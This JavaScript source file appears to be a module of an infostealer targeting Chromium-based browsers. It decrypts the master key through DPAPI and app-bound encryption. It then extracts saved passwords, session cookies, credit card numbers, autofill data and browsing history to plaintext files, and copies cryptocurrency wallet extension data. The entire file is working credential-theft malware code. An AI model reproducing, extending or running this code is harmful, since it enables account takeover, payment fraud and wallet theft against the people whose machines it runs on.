import fs from "fs-extra";
import path from "path";
import crypto from "crypto";
import Database from "better-sqlite3";
import { chromiumBases } from "./paths.js";
import { dpapiDecrypt } from "./win32.js";
import { appBoundKey } from "./appbound.js";
import { copyDb, write, bump, log, safeName, copyLimited } from "./util.js";
import { abeDump } from "./abe.js";

const SKIP = /^(Guest Profile|System Profile|Snapshot|ShaderCache|GrShaderCache|Crashpad|BrowserMetrics|component_crx_cache)$/i;
const DEST = (b, p) => `Principal Data/${safeName(b)}/${safeName(p)}`;

function toText(buf) {
  let zeros = 0;
  const n = Math.min(buf.length, 64);
  for (let i = 1; i < n; i += 2) if (buf[i] === 0) zeros++;
  const pairs = Math.floor(n / 2);
  const s = pairs && zeros > pairs * 0.6 ? buf.toString("utf16le") : buf.toString("utf8");
  return s.replace(/\x00+$/, "");
}

function decryptValue(buf, key, abeKey) {
  if (!buf || !buf.length) return "";
  const head = buf.subarray(0, 3).toString();

  if (head === "v20") {
    if (!abeKey) {
      bump("v20_ko");
      return "";
    }
    const d = crypto.createDecipheriv("aes-256-gcm", abeKey, buf.subarray(3, 15));
    d.setAuthTag(buf.subarray(buf.length - 16));
    return toText(Buffer.concat([d.update(buf.subarray(15, buf.length - 16)), d.final()]));
  }
  if (head === "v10" || head === "v11") {
    if (!key) return "";
    const d = crypto.createDecipheriv("aes-256-gcm", key, buf.subarray(3, 15));
    d.setAuthTag(buf.subarray(buf.length - 16));
    return toText(Buffer.concat([d.update(buf.subarray(15, buf.length - 16)), d.final()]));
  }
  if (buf.subarray(0, 2).toString("hex") === "0100") return toText(dpapiDecrypt(buf));
  return toText(buf);
}

async function masterKey(dir) {
  for (const p of [path.join(dir, "Local State"), path.join(path.dirname(dir), "Local State")]) {
    if (!fs.existsSync(p)) continue;
    try {
      const st = JSON.parse(await fs.readFile(p, "utf8"));
      const b64 = st?.os_crypt?.encrypted_key;
      if (!b64) continue;
      return dpapiDecrypt(Buffer.from(b64, "base64").subarray(5));
    } catch (e) {
      log(`masterKey ${p}: ${e.message}`);
    }
  }
  return null;
}

function profilesOf(dir) {
  if (!fs.existsSync(dir)) return [];
  const out = [];
  if (fs.existsSync(path.join(dir, "Cookies")) || fs.existsSync(path.join(dir, "Network"))) out.push(dir);
  for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
    if (!e.isDirectory() || SKIP.test(e.name)) continue;
    const p = path.join(dir, e.name);
    if (fs.existsSync(path.join(p, "Cookies")) || fs.existsSync(path.join(p, "Network", "Cookies"))) out.push(p);
  }
  return out;
}

function cookiePath(p) {
  const a = path.join(p, "Network", "Cookies");
  return fs.existsSync(a) ? a : path.join(p, "Cookies");
}

async function cookies(browser, profile, key, abeKey, dest) {
  const ck = cookiePath(profile);
  if (!fs.existsSync(ck)) return;

  const db = await copyDb(`.tmp/${safeName(path.basename(profile))}-cookies.sqlite`, ck);
  if (!db) return;

  const lines = [];
  try {
    const d = new Database(db, { readonly: true });
    for (const r of d.prepare("SELECT host_key,name,encrypted_value,path,expires_utc,is_secure FROM cookies").all()) {
      let v = "";
      try {
        v = decryptValue(r.encrypted_value, key, abeKey);
      } catch {}
      if (!v) continue;
      const exp = r.expires_utc ? Math.floor(r.expires_utc / 1e6 - 11644473600) : 0;
      lines.push([r.host_key, r.host_key.startsWith(".") ? "TRUE" : "FALSE", r.path, r.is_secure ? "TRUE" : "FALSE", exp, r.name, v].join("\t"));
      bump("cookies");
    }
    d.close();
  } catch (e) {
    log(`cookies: ${e.message}`);
  }
  if (lines.length) await write(`${dest}/cookies.txt`, lines.join("\n"));
  await fs.remove(db);
}

async function dumpProfile(browser, profile, key, abeKey, handled) {
  const label = safeName(path.basename(profile));
  const dest = DEST(browser, label);
  const haveAbe = handled.has(`${browser}/${path.basename(profile)}`);

  const pwDb = path.join(profile, "Login Data");
  if (fs.existsSync(pwDb) && !haveAbe) {
    const db = await copyDb(`.tmp/${label}-login.sqlite`, pwDb);
    if (db) {
      const out = [];
      try {
        const d = new Database(db, { readonly: true });
        for (const r of d.prepare("SELECT origin_url,username_value,password_value FROM logins").all()) {
          let v = "";
          try {
            v = decryptValue(r.password_value, key, abeKey);
          } catch {}
          if (!v && !r.username_value) continue;
          out.push(`URL: ${r.origin_url}\nUSER: ${r.username_value}\nPASS: ${v}\n`);
          bump("passwords");
        }
        d.close();
      } catch (e) {
        log(`logins: ${e.message}`);
      }
      if (out.length) await write(`${dest}/passwords.txt`, out.join("\n"));
      await fs.remove(db);
    }
  }

  const wd = path.join(profile, "Web Data");
  if (fs.existsSync(wd)) {
    const db = await copyDb(`.tmp/${label}-web.sqlite`, wd);
    if (db) {
      const fill = [];
      const cards = [];
      try {
        const d = new Database(db, { readonly: true });
        for (const r of d.prepare("SELECT name,value FROM autofill").all()) {
          fill.push(`${r.name}: ${r.value}`);
          bump("autofills");
        }
        if (!haveAbe) {
          for (const r of d.prepare("SELECT name_on_card,card_number_encrypted,expiration_month,expiration_year FROM credit_cards").all()) {
            if (!r.card_number_encrypted) continue;
            let n = "";
            try {
              n = decryptValue(r.card_number_encrypted, key, abeKey);
            } catch {}
            if (n) {
              cards.push(`${r.name_on_card} | ${n} | ${r.expiration_month}/${r.expiration_year}`);
              bump("cards");
            }
          }
        }
        d.close();
      } catch {}
      if (fill.length) await write(`${dest}/auto_fills.txt`, fill.join("\n"));
      if (cards.length) await write(`${dest}/cards.txt`, cards.join("\n"));
      await fs.remove(db);
    }
  }

  const hi = path.join(profile, "History");
  if (fs.existsSync(hi)) {
    const db = await copyDb(`.tmp/${label}-hist.sqlite`, hi);
    if (db) {
      const out = [];
      try {
        const d = new Database(db, { readonly: true });
        for (const r of d.prepare("SELECT url,title,visit_count FROM urls ORDER BY last_visit_time DESC LIMIT 2000").all()) {
          out.push(`${r.url} | ${r.title} | ${r.visit_count}`);
          bump("history");
        }
        d.close();
      } catch {}
      if (out.length) await write(`${dest}/history.txt`, out.join("\n"));
      await fs.remove(db);
    }
  }

  if (!haveAbe) await cookies(browser, profile, key, abeKey, dest);

  const ext = path.join(profile, "Local Extension Settings");
  if (fs.existsSync(ext)) {
    await copyLimited(`Principal Data/_others/Wallets/Ext/${safeName(browser)}/${label}`, ext, { maxTotalBytes: 4e6 });
  }
}

export async function collectChromium() {
  const only = process.env.ONLY;
  const handled = await abeDump();

  for (const { name, dir } of chromiumBases()) {
    if (only && name !== only) continue;
    let profiles = profilesOf(dir);
    if (only) profiles = profiles.slice(0, 1);
    if (!profiles.length) continue;

    const key = await masterKey(dir).catch(() => null);
    const abeKey = await appBoundKey(path.join(dir, "Local State")).catch(() => null);
    for (const profile of profiles) await dumpProfile(name, profile, key, abeKey, handled);
  }
}